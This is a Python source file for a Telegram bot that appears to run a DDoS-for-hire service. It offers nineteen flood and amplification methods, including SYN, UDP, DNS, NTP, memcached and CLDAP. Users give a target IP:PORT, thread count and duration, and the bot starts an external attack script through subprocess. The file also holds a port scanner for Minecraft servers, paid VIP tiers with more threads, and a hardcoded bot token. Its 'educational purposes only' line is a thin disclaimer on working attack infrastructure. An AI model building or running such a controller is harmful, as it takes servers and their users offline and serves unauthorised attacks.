# start.py
import subprocess
import threading
import socket
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes
import asyncio
import time
import logging

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# Configuration
BOT_TOKEN = "8458872310:AAFLv38vIePwGrl8ccSGK-eDX2FS2Jcmj4E"
ADMIN_ID = 7596961638
VIP_USERS = {}
MAX_THREADS_NORMAL = 5
MAX_THREADS_VIP = 30
MAX_RECONNECT_ATTEMPTS = 5

METHODS = {
    "MCBOT": "Minecraft Bot Attack",
    "FIVEM": "FiveM Server Attack", 
    "CPS": "Connections Per Second",
    "VSE": "Valve Source Engine",
    "NTP": "NTP Amplification",
    "CHAR": "Character Generator",
    "UDP": "UDP Flood",
    "SYN": "SYN Flood",
    "DNS": "DNS Amplification",
    "TS3": "TeamSpeak3 Attack",
    "CONNECTION": "Connection Flood",
    "MCPE": "Minecraft PE Attack",
    "RDP": "RDP Attack",
    "MEM": "Memcached Attack",
    "ICMP": "ICMP Flood",
    "ARD": "Apple Remote Desktop",
    "TCP": "TCP Flood",
    "CLDAP": "CLDAP Reflection",
    "MINECRAFT": "Minecraft Protocol"
}

class DDoSBot:
    def __init__(self):
        self.app = None
        self.reconnect_attempts = 0
        self.is_running = False
        
    def initialize_bot(self):
        """Initialize bot with handlers"""
        try:
            self.app = Application.builder().token(BOT_TOKEN).build()
            self.setup_handlers()
            logger.info("Bot initialized successfully")
            return True
        except Exception as e:
            logger.error(f"Failed to initialize bot: {e}")
            return False

    def setup_handlers(self):
        """Setup command handlers"""
        self.app.add_handler(CommandHandler("start", self.start))
        self.app.add_handler(CommandHandler("infoweb", self.info_web))
        self.app.add_handler(CommandHandler("methods", self.show_methods))
        self.app.add_handler(CommandHandler("vip", self.vip))
        
        for method in METHODS.keys():
            self.app.add_handler(CommandHandler(method, self.attack))

    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /start command"""
        user_id = update.effective_user.id
        is_vip = self.is_vip(user_id)
        
        welcome_msg = f"""
DDoS Bot - Layer 4

Welcome to the security testing tool!

Available Commands:
/start - Show bot information
/infoweb <url> - Scan website information
/methods - Show attack methods
/vip <id> <days> - Grant VIP (Admin only)

Attack Methods: /TCP, /UDP, /SYN, /MINECRAFT, etc.

VIP Status: {is_vip}
Max Threads: {MAX_THREADS_VIP if is_vip else MAX_THREADS_NORMAL}

For educational purposes only.
        """
        await update.message.reply_text(welcome_msg)

    async def info_web(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /infoweb command"""
        if len(context.args) < 1:
            await update.message.reply_text("Usage: /infoweb <url>")
            return
            
        url = context.args[0]
        if not url.startswith(('http://', 'https://')):
            url = 'http://' + url
            
        try:
            domain = url.split('//')[-1].split('/')[0]
            ip = socket.gethostbyname(domain)
            
            minecraft_ports = [25565, 25566, 25567, 25568, 25569, 25570]
            open_ports = []
            
            for port in minecraft_ports:
                try:
                    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                        sock.settimeout(2)
                        result = sock.connect_ex((ip, port))
                        if result == 0:
                            open_ports.append(port)
                except:
                    continue
                
            response = f"""
Website Information: {url}

IP Address: {ip}
Open Minecraft Ports: {', '.join(map(str, open_ports)) if open_ports else 'None'}

Scanned Ports: 25565, 25566, 25567, 25568, 25569, 25570
            """
            await update.message.reply_text(response)
            
        except Exception as e:
            await update.message.reply_text(f"Error: {str(e)}")

    async def show_methods(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /methods command"""
        methods_text = "Available Attack Methods:\n\n"
        for method, description in METHODS.items():
            methods_text += f"/{method} - {description}\n"
            
        methods_text += f"\nUsage: /METHOD IP:PORT THREADS DURATION"
        methods_text += f"\nVIP: {MAX_THREADS_VIP} threads | Normal: {MAX_THREADS_NORMAL} threads"
        
        await update.message.reply_text(methods_text)

    async def vip(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /vip command"""
        user_id = update.effective_user.id
        
        if user_id != ADMIN_ID:
            await update.message.reply_text("Only Admin can grant VIP!")
            return
            
        if len(context.args) < 2:
            await update.message.reply_text("Usage: /vip <user_id> <days>")
            return
            
        try:
            target_id = int(context.args[0])
            days = int(context.args[1])
            expiry = time.time() + (days * 86400)
            
            VIP_USERS[target_id] = expiry
            await update.message.reply_text(f"VIP granted for user {target_id} for {days} days!")
        except ValueError:
            await update.message.reply_text("Invalid user_id or days")

    async def attack(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle attack commands"""
        user_id = update.effective_user.id
        method = update.message.text.split(' ')[0][1:].upper()
        
        is_vip = self.is_vip(user_id)
        max_threads = MAX_THREADS_VIP if is_vip else MAX_THREADS_NORMAL
        
        if len(context.args) < 3:
            await update.message.reply_text(
                f"Usage: /{method} IP:PORT THREADS DURATION\n\n"
                f"VIP: {MAX_THREADS_VIP} threads | Normal: {MAX_THREADS_NORMAL} threads\n"
                f"Your VIP Status: {is_vip}"
            )
            return
            
        try:
            target = context.args[0]
            threads = int(context.args[1])
            duration = int(context.args[2])
            
            if ':' not in target:
                await update.message.reply_text("Target format must be IP:PORT")
                return
                
            ip, port = target.split(':')
            port = int(port)
            
            if threads > max_threads:
                await update.message.reply_text(
                    f"Thread limit exceeded! Maximum: {max_threads} threads\n"
                    f"Your VIP Status: {is_vip}"
                )
                return
                
        except ValueError:
            await update.message.reply_text("Invalid threads or duration")
            return
        except Exception as e:
            await update.message.reply_text(f"Error: {str(e)}")
            return

        status_msg = await update.message.reply_text("Starting attack...")
        
        try:
            cmd = ['python3', 'START.PY', method, ip, str(port), str(threads), str(duration)]
            
            def run_attack():
                try:
                    subprocess.run(cmd, timeout=duration + 10, check=True)
                except subprocess.TimeoutExpired:
                    logger.warning("Attack process timeout")
                except subprocess.CalledProcessError as e:
                    logger.error(f"Attack process failed: {e}")
                except Exception as e:
                    logger.error(f"Unexpected error in attack: {e}")
                
            thread = threading.Thread(target=run_attack)
            thread.daemon = True
            thread.start()
            
            success_msg = f"""
Attack Started Successfully

Method: {method}
Target: {ip}:{port}
Threads: {threads}
Duration: {duration}s
VIP Status: {is_vip}

Running...
            """
            await status_msg.edit_text(success_msg)
            
            await asyncio.sleep(duration + 2)
            await update.message.reply_text(f"Attack {method} completed!")
            
        except Exception as e:
            await status_msg.edit_text(f"Failed to start attack: {str(e)}")

    def is_vip(self, user_id):
        """Check if user has VIP status"""
        if user_id in VIP_USERS:
            if time.time() < VIP_USERS[user_id]:
                return True
            else:
                del VIP_USERS[user_id]
        return False

    async def handle_error(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle errors"""
        logger.error(f"Exception while handling update: {context.error}")

    def run_with_reconnect(self):
        """Run bot with reconnection logic"""
        self.is_running = True
        
        while self.is_running and self.reconnect_attempts < MAX_RECONNECT_ATTEMPTS:
            try:
                if self.initialize_bot():
                    self.app.add_error_handler(self.handle_error)
                    logger.info("Starting bot polling...")
                    self.app.run_polling()
                    break
                else:
                    raise Exception("Failed to initialize bot")
                    
            except Exception as e:
                self.reconnect_attempts += 1
                logger.error(f"Bot crashed (attempt {self.reconnect_attempts}/{MAX_RECONNECT_ATTEMPTS}): {e}")
                
                if self.reconnect_attempts < MAX_RECONNECT_ATTEMPTS:
                    logger.info(f"Reconnecting in 10 seconds...")
                    time.sleep(10)
                else:
                    logger.error("Max reconnection attempts reached. Stopping bot.")
                    self.is_running = False
                    break

    def stop(self):
        """Stop the bot"""
        self.is_running = False
        if self.app:
            self.app.stop()
        logger.info("Bot stopped")

if __name__ == "__main__":
    bot = DDoSBot()
    
    try:
        bot.run_with_reconnect()
    except KeyboardInterrupt:
        logger.info("Received interrupt signal")
    except Exception as e:
        logger.error(f"Fatal error: {e}")
    finally:
        bot.stop()
